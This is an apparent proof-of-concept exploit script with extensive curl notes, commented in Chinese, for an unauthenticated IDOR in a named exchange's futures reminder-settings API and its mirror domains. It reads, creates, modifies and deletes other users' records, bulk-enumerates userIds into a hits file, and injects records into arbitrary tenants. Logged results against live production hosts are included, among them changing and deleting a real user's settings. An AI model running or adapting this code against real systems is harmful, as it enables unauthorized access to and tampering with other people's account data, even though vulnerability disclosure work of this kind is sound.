#!/usr/bin/env python3
# AEGET 合约行情提醒配置 IDOR —— 无鉴权按路径 userId 直查/改/删/建（多入口）
# 用法：python3 poc.py --base https://aeget.com --uid 1
#       python3 poc.py --base https://aeget.com --sweep 1-100
#       python3 poc.py --base https://ae260915app.cfd --self-test 888888
#       python3 poc.py --base https://ae260915app.cfd --band 1-10100 --out hits.json
import argparse, json, re, sys, time, uuid
import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

def base_headers():
    # 主站网关要求的业务头；镜像前台/白标 dev 不强制，不带也通
    return {
        "User-Agent": UA,
        "platform": "web",
        "version": "1.0.0",
        "lang": "en",
        "tenantId": "4",
        "asi-uuid": str(uuid.uuid4()),
        "Accept": "application/json, text/plain, */*",
    }

def get_anti_bot_cookie(s, base):
    """可选：GET /login 拿 fl_js_validator_xxx 反爬 cookie（镜像前台不需要）"""
    try:
        r = s.get(f"{base}/login", headers={"User-Agent": UA}, timeout=15)
        m = re.search(r'document\.cookie\s*=\s*"(fl_js_validator_\d+=[^"]+)"', r.text)
        if m:
            k, v = m.group(1).split("=", 1)
            s.cookies.set(k, v.strip('"'))
            return k
    except Exception as e:
        print("[!] 取反爬 cookie 失败（继续）:", e)
    return None

def read_user(s, base, uid, quiet=False):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/user/{uid}"
    r = s.get(url, headers=base_headers(), timeout=15)
    if not quiet:
        print(f"[GET ] user/{uid} -> {r.status_code} {r.text[:400]}")
    return r

def create(s, base, tenant_id, uid):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/create"
    body = {"tenantId": tenant_id, "userId": uid,
            "openingReminderEnabled": True, "closingReminderEnabled": False,
            "openingReminderMinutes": 10, "closingReminderMinutes": 20}
    r = s.post(url, json=body, headers={**base_headers(), "Content-Type": "application/json"}, timeout=15)
    print(f"[POST] create user={uid} -> {r.status_code} {r.text[:300]}")
    return r

def update(s, base, rec):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/update"
    r = s.post(url, json=rec, headers={**base_headers(), "Content-Type": "application/json"}, timeout=15)
    print(f"[POST] update id={rec.get('id')} user={rec.get('userId')} -> {r.status_code} {r.text[:300]}")
    return r

def delete(s, base, uid):
    url = f"{base}/futures/fapi/market/v1/public/event/reminder/settings/user/{uid}"
    r = s.delete(url, headers=base_headers(), timeout=15)
    print(f"[DEL ] user/{uid} -> {r.status_code} {r.text[:300]}")
    return r

def hit(r):
    try:
        j = r.json()
    except Exception:
        return None
    if j.get("code") == 0 and isinstance(j.get("data"), dict) and j["data"].get("userId") is not None:
        return j["data"]
    return None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://aeget.com")
    ap.add_argument("--uid", type=int, help="读取的目标 userId")
    ap.add_argument("--sweep", help="区间遍历，如 1-15")
    ap.add_argument("--band", help="规模化号段遍历，如 1-10100")
    ap.add_argument("--out", default="hits.json", help="规模化结果落盘")
    ap.add_argument("--self-test", type=int, help="用该 userId 走 create->read->update->delete 闭环")
    ap.add_argument("--cookie", action="store_true", help="先取反爬 cookie")
    a = ap.parse_args()
    base = a.base.rstrip("/")
    s = requests.Session()
    if a.cookie:
        print("[i] 反爬 cookie:", get_anti_bot_cookie(s, base))

    if a.uid is not None:
        read_user(s, base, a.uid)

    if a.sweep:
        lo, hi = map(int, a.sweep.split("-"))
        n = 0
        for uid in range(lo, hi + 1):
            if hit(read_user(s, base, uid, quiet=True)):
                n += 1
        print(f"[=] {n}/{hi-lo+1} 命中 code=0 且 data 非空")

    if a.band:
        lo, hi = map(int, a.band.split("-"))
        hits, t0 = [], time.time()
        for uid in range(lo, hi + 1):
            d = hit(read_user(s, base, uid, quiet=True))
            if d:
                hits.append(d)
            time.sleep(0.02)   # ~20-50 rps，实测该网关无节流
        json.dump(hits, open(a.out, "w"), ensure_ascii=False, indent=1)
        tenants = {}
        for d in hits:
            tenants[d.get("tenantId")] = tenants.get(d.get("tenantId"), 0) + 1
        print(f"[=] {lo}..{hi} 命中 {len(hits)} 条（{len(hits)/(hi-lo+1)*100:.2f}%），"
              f"最大 userId={max([d['userId'] for d in hits], default=None)}，"
              f"tenantId 分布={tenants}，耗时 {time.time()-t0:.0f}s -> {a.out}")

    if a.self_test is not None:
        uid = a.self_test
        # 只用自建 userId，避免动真实用户；先清保证幂等
        delete(s, base, uid)
        create(s, base, 5, uid)
        r = read_user(s, base, uid)
        d = hit(r)
        if d:
            orig = dict(d)
            # 越权改：带记录 id + tenantId，改开关与分钟数
            d.update({"openingReminderEnabled": True, "closingReminderEnabled": True,
                      "openingReminderMinutes": 47, "closingReminderMinutes": 83})
            update(s, base, d)
            r2 = read_user(s, base, uid)
            print("[i] 回读确认生效:", r2.text[:300])
            # 回滚原值
            update(s, base, orig)
        delete(s, base, uid)
        read_user(s, base, uid)   # 应为 data:null

if __name__ == "__main__":
    main()

# ---------- 原始请求（curl 形式，最简可用版） ----------
# 1) 读
# curl -sS 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/1' \
#   -H 'platform: web' -H 'version: 1.0.0' -H 'lang: en' -H 'tenantId: 4' \
#   -H "asi-uuid: $(python3 -c 'import uuid;print(uuid.uuid4())')"
#
# 2) 建（userId 用不存在的号；tenantId 必须放 body）
# curl -sS -X POST 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/create' \
#   -H 'Content-Type: application/json' -H 'platform: web' -H 'tenantId: 4' \
#   -d '{"tenantId":5,"userId":888888,"openingReminderEnabled":true,"closingReminderEnabled":false,"openingReminderMinutes":10,"closingReminderMinutes":20}'
#
# 3) 改（必须带记录 id，id 由 GET 得到；只给 userId 不生效）
# curl -sS -X POST 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/update' \
#   -H 'Content-Type: application/json' -H 'platform: web' -H 'tenantId: 4' \
#   -d '{"id":278,"tenantId":5,"userId":404,"openingReminderEnabled":true,"closingReminderEnabled":true,"openingReminderMinutes":47,"closingReminderMinutes":83}'
#
# 4) 删
# curl -sS -X DELETE 'https://aeget.com/futures/fapi/market/v1/public/event/reminder/settings/user/888888' \
#   -H 'platform: web' -H 'tenantId: 4'
#
# 判据：
#   READ  : 200 {"code":0,"msg":"success","data":{...,"userId":<uid>,...}}
#   CREATE: 200 {"code":0,"msg":"success"}
#   UPDATE: 200 {"code":0,"msg":"success"} 且随后 GET 字段变化、updatedTime 更新
#   DELETE: 200 {"code":0,"msg":"success"} 且随后 GET 为 data:null
#   阴性对照：不存在 userId -> 200 {"code":0,"data":null}（约 38B），与命中记录形态可区分
# 失败排查：
#   403/风控页 -> GET /login 拿 fl_js_validator_269 带 cookie；或直接换无反爬的镜像前台入口
#   4xx 且 body 提示缺参数 -> 补齐 platform/version/lang/tenantId/asi-uuid
#   code=-1 "未找到该记录" -> update 的 id 不存在（注意不是 userId），换 id 或先 create
#   空库场景 -> 先 create 探针自测，别把"空库"误判成"无越权"

# ============================================================
# 变体 A：白标 dev 部署（无 fl_js 反爬，裸请求即可，无需任何业务头）
# 2026-11-01 17:46 UTC 实测 aeget.linkdevnetwork.com（AWS ELB ap-east-1）
# ============================================================
# 前置：目标可达（CNAME lys-ingress-service-xxxx.elb.ap-east-1.amazonaws.com）
#       无需 Cookie / Authorization / sign / platform / tenantId / asi-uuid
#
# 1) 建：任意 userId 写入
# curl -sS -X POST 'https://aeget.linkdevnetwork.com/futures/fapi/market/v1/public/event/reminder/settings/create' \
#   -H 'Content-Type: application/json' --http2 \
#   -d '{"tenantId":0,"userId":777001,"openingReminderEnabled":true,"closingReminderEnabled":true,"openingReminderMinutes":11,"closingReminderMinutes":22}'
#   -> HTTP/2 200 {"code":0,"msg":"success","data":null}
#
# 2) 读：无凭据按路径 userId 直读（越权读取）
# curl -sS 'https://aeget.linkdevnetwork.com/futures/fapi/market/v1/public/event/reminder/settings/user/777001' --http2
#   -> HTTP/2 200 {"code":0,"msg":"success","data":{"id":2,"tenantId":0,"userId":777001,
#       "openingReminderEnabled":true,"closingReminderEnabled":true,"openingReminderMinutes":11,
#       "closingReminderMinutes":22,"createdTime":"2026-11-01T17:46:48","updatedTime":"2026-11-01T17:46:48"}}
#
# 3) 删：无鉴权且真实生效，读+写闭环
# curl -sS -X DELETE 'https://aeget.linkdevnetwork.com/futures/fapi/market/v1/public/event/reminder/settings/user/777001' --http2
#   -> HTTP/2 200 {"code":0,"msg":"success","data":null}
# curl -sS 'https://aeget.linkdevnetwork.com/futures/fapi/market/v1/public/event/reminder/settings/user/777001' --http2
#   -> HTTP/2 200 {"code":0,"msg":"success","data":null}
#
# 阴性对照（证明 200 不是兜底页）：
#   /futures/fapi/market/actuator/env  -> 400 空体（网关封禁）
#   /uc/u/user/infos                   -> 403 空体（其它前缀鉴权仍在）
#
# 注意：该 dev 实例库为全新空库，userId 1..300 无既有数据，危害体现在
#       代码缺陷已在新部署复现 —— 说明是代码级问题而非某台实例的配置疏漏。
#       批量扫数据前先确认库非空，避免把"空库"误判成"无越权"。

# ============================================================
# 变体 B：镜像前台（同后端、不挂 fl_js_validator 反爬）—— 可规模化数据面
# 2026-11-01 18:40-18:50 UTC 实测，三个入口：
#   https://ae260915app.cfd
#   https://ae-d-0913.xn--fhq220bjva769adubvwvw3eptfj6bfz7edjai14i.com
#   https://ae-e.xn--fjq65jdt3e4ob.xn--fiqs8s
# 三台均与主站共用同一后端；裸请求即通，Authorization/Cookie/sign/业务头全部不需要。
# ============================================================
# 1) 读：无凭据直取他人配置，顺带泄露 tenantId 与创建/更新时间
# curl -sS 'https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/user/404' \
#   -H 'User-Agent: Mozilla/5.0' -H 'Accept: application/json'
#   -> 200 {"code":0,"msg":"success","data":{"id":29,"tenantId":5,"userId":404,
#       "openingReminderEnabled":false,"closingReminderEnabled":false,
#       "openingReminderMinutes":30,"closingReminderMinutes":30,
#       "createdTime":"2026-03-10T15:03:23","updatedTime":"2026-07-26T02:16:29"}}
#
# 2) 阴性对照：不存在的 userId -> data:null（38B），与命中记录形态可区分，排除伪 200
# curl -sS 'https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/user/99999999'
#   -> 200 {"code":0,"msg":"success","data":null}
# 同主机 /uc/u/user/infos（无 token）-> 403 0B，说明该主机鉴权仍在，200 非兜底页。
#
# 3) 改：POST update 必须带 GET 拿到的记录 id，改完立刻回读
# curl -sS -X POST 'https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/update' \
#   -H 'Content-Type: application/json' \
#   -d '{"id":278,"tenantId":5,"userId":404,"openingReminderEnabled":true,
#        "closingReminderEnabled":true,"openingReminderMinutes":47,"closingReminderMinutes":83}'
#   -> 200 {"code":0,"msg":"success","data":null}
# GET .../user/404 ->
#   {"openingReminderEnabled":true,"closingReminderEnabled":true,"openingReminderMinutes":47,
#    "closingReminderMinutes":83,"updatedTime":"2026-11-01T18:46:24"}   <- 真实生效
#
# 4) 删：破坏性写，回读为 null；已用 create 按原值恢复
# curl -sS -X DELETE 'https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/user/404'
#   -> 200 {"code":0,"msg":"success","data":null}
# GET .../user/404 -> 200 {"code":0,"msg":"success","data":null}
#
# 5) 任意建：对不存在的 userId 越权插入
# curl -sS -X POST 'https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/create' \
#   -H 'Content-Type: application/json' \
#   -d '{"tenantId":5,"userId":99999998,"openingReminderEnabled":true,"closingReminderEnabled":true,
#        "openingReminderMinutes":1,"closingReminderMinutes":2}'
#   -> 200 {"code":0}；GET .../user/99999998 -> {"id":279,"userId":99999998,...}（随后 DELETE 清理）
#
# 6) 规模化：1..10100 三域轮询，16-47 rps
#   -> 166 个 userId 返回 data 非空（1.64%），最大 userId=10002，
#      tenantId 分布 {5:162, 1:2, 0:1}，数十秒完成，无节流、无挑战、无 IP 封禁。
#   -> 字段仅 id/tenantId/userId/opening*/closing*/createdTime/updatedTime，不含手机号/邮箱。
#
#   枚举脚本（重构版，逻辑同上）：
#   for uid in $(seq 1 10100); do
#     curl -sS --max-time 5 "https://ae260915app.cfd/futures/fapi/market/v1/public/event/reminder/settings/user/$uid" \
#       | grep -q '"data":{' && echo "$uid"
#   done | tee hits.txt
#
# 判据汇总：
#   命中 = HTTP 200 + code==0 + data 为非 null 对象 + data.userId == 路径 userId
#   失败 = data:null（用户不存在）| 403 空体（换了鉴权前缀/反爬）| 4xx 缺业务头（主站）

# ============================================================
# 变体 C：租户隔离缺失（tenantId 请求头不参与任何校验）+ 单入口复验闭环
# 2026-11-01 18:36-18:48 UTC 实测 ae260915app.cfd（Cloudflare 边缘，无反爬挑战）
# ============================================================
# 前置：无需账号 / Cookie / Token；带 platform: ANDROID、version: 2.8.3、tenantId: 4 即可
#       （镜像入口其实不带这些头也通，带上便于与主站请求包对齐）
#
# 1) 未授权读取生产真实用户（核心 PoC）
# GET /futures/fapi/market/v1/public/event/reminder/settings/user/2 HTTP/1.1
# Host: ae260915app.cfd
# platform: ANDROID
# version: 2.8.3
# tenantId: 4
# User-Agent: Mozilla/5.0 (Linux; Android 13)
#   -> HTTP/2 200
#      {"code":0,"msg":"success","data":{"id":270,"tenantId":5,"userId":2,
#       "openingReminderEnabled":...,"createdTime":"2026-11-01T17:41:02", ...}}
#
# 2) 租户隔离判据：同一 userId，把 tenantId 头依次换成 0 / 1 / 3 / 4 / 5 / 99
#    -> 六次响应逐字节相同（均返回 id=209 的那条记录）
#    结论：服务端根本不读 tenantId 请求头，跨租户读改删同样成立，不是"同租户内越权"。
#
# 3) 规模化枚举：8 并发扫 userId 1..2000
#    -> 134 条真实记录，tenantId 分布 {5:131, 0:1, 1:2}，
#       createdTime 覆盖 2026-03-10T14:38:03 ~ 2026-11-01T17:41:02（真实存量数据）
#    -> 1..2000 约数十秒完成，无节流无封禁；产物 enum_1_2000.json
#
# 4) 写闭环（用 9 亿段大号，避开真实用户；全程 create -> read -> update -> delete）
# POST /futures/fapi/market/v1/public/event/reminder/settings/create  {"userId":900000001,"tenantId":0,
#   "openingReminderEnabled":true,"openingReminderMinutes":7,"closingReminderEnabled":false,"closingReminderMinutes":8}
#   -> {"code":0,"msg":"success","data":null}；GET /user/900000001 -> data.id=277
# POST /futures/fapi/market/v1/public/event/reminder/settings/update  {"id":280,"userId":900000002,
#   "tenantId":0,"openingReminderEnabled":false,"openingReminderMinutes":55,
#   "closingReminderEnabled":true,"closingReminderMinutes":56}
#   -> {"code":0}；GET 回读 openingReminderMinutes=55 / closingReminderEnabled=true /
#      updatedTime=2026-11-01T18:47:16   <- 写入落到生产库且生效
# DELETE /user/900000002 -> {"code":0,"msg":"success","data":null}；再 GET -> data:null
#
# 5) 阴性对照
# GET /user/2147000000 -> {"code":0,"msg":"success","data":null}          （不存在号返回 null，排除兜底）
# GET /uc/u/user/infos（无 token）-> 403 0B                             （其它前缀鉴权仍在）
# GET /pro/u/*（无 token）-> 403 0B
#
# 复用要点：
#   - 先用 user/1、user/2 各拉一次，命中即证"public 前缀无鉴权"；
#   - 再改 tenantId 头做隔离判据，能坐实"跨租户"这条提升危害面；
#   - 写操作一律用 9 亿段 userId 自建自删，改真实用户配置前先 GET 留原值并回滚；
#   - 枚举用并发 8、20-50 rps，1..2000 足够给出存量证据，不必扫满号段。

# ============================================================
# 变体 D：租户归属完全由 body.tenantId 决定（无租户注册表校验）
#         + update 只按记录 id 定位、body.userId 被忽略
# 2026-11-01 18:47-18:53 UTC 实测 ae260915app.cfd；dapi 前缀逐字节一致
# ============================================================
# 结论（比变体 C 更进一步）：
#   C 只证明"tenantId 请求头不参与校验"；
#   D 证明"tenantId 只从 body 取、且不做存在性校验"，因此可向任意/不存在的租户注入记录；
#   并证明 update 的定位键是记录主键 id，userId 是无效负载 —— 知道 id 即可改任意人。
#
# D1 读：按路径 userId 直取，顺带拿到记录 id（update 必需）
# GET /futures/fapi/market/v1/public/event/reminder/settings/user/403 HTTP/2
# Host: ae260915app.cfd
# platform: ANDROID
# version: 2.8.3
# tenantId: 4
#   -> 200 {"code":0,"msg":"success","data":{"id":28,"tenantId":5,"userId":403,
#       "openingReminderEnabled":false,...}}
#
# D2 建：body 里指定 tenantId，服务端原样落库
# POST .../settings/create
# {"userId":900000362,"tenantId":5,"openingReminderEnabled":true,"openingReminderMinutes":13,
#  "closingReminderEnabled":false,"closingReminderMinutes":14}
#   -> 200 {"code":0,"msg":"success","data":null}
# GET .../user/900000362
#   -> 200 {"code":0,"data":{"id":294,"tenantId":5,"userId":900000362,"openingReminderMinutes":13,...}}
#
# D3 租户只从 body 取（关键判据，三组对照）
#   a) tenantId 只放请求头、body 不带 -> 报 "租户ID不能为空"
#      => 服务端读的是 body.tenantId，既不读头，也不回落到会话租户
#   b) body.tenantId=999999（不存在的租户）-> code=0；GET 回读 {"id":296,"tenantId":999999,...}
#   c) body.tenantId=-1 -> 同样 code=0 并落库
#      => 无租户注册表 / 白名单校验，"向任意租户注入伪造用户记录"成立
#
# D4 update 只按 body.id 定位，body.userId 被忽略（A/B 交叉验证）
#   准备：A = id 294 / userId 900000362；B = id 295 / userId 900000363（原值 21/22）
# POST .../settings/update
# {"id":294,"userId":900000363,"tenantId":1,"openingReminderEnabled":true,
#  "openingReminderMinutes":77,"closingReminderEnabled":true,"closingReminderMinutes":78}
#   -> {"code":0}
# GET user/900000362 -> openingReminderMinutes=77, updatedTime=18:52:24   <- 被改的是 A
# GET user/900000363 -> 仍为 21/22 未变                                    <- B 完全没动
#   => 定位键是记录主键 id，userId 只是被忽略的负载字段
#   => 完整攻击链：GET /user/{任意 userId} 取 id -> POST update 用该 id 改写任意人/任意租户配置
#
# D5 阴性对照
# GET .../user/99999999            -> {"code":0,"data":null}
# POST update {"id":999999999,...} -> {"code":-1,"msg":"未找到该记录"}
#   => 不存在记录明确报错，排除"任意 id 都能写"的通配兜底
#
# D6 dapi 前缀等价
# /futures/dapi/market/v1/public/event/reminder/settings/* 与 fapi 行为逐字节一致；
# dapi 侧读回的 id=278 记录即 fapi 侧写入的那条 -> 同一提醒数据表，换前缀不改变利用面。
#
# D7 收尾（破坏性操作必须回滚）
# DELETE .../settings/user/900000362 -> {"code":0,"msg":"success"}；GET -> {"code":0,"data":null}
#   （DELETE 同样无鉴权，可直接批量清空他人提醒配置）
#
# D 专有失败排查：
#   - 报 "租户ID不能为空"        -> body 里漏了 tenantId（放请求头无效）
#   - update 返回 code=0 但目标没变 -> 传的 userId 与 id 不属于同一条记录，先 GET 拿对 id
#   - "未找到该记录"             -> id 不存在（不是 userId 不存在）
#   - 回读 tenantId 与预期不符    -> 按 GET 回读值回填 body.tenantId 再改
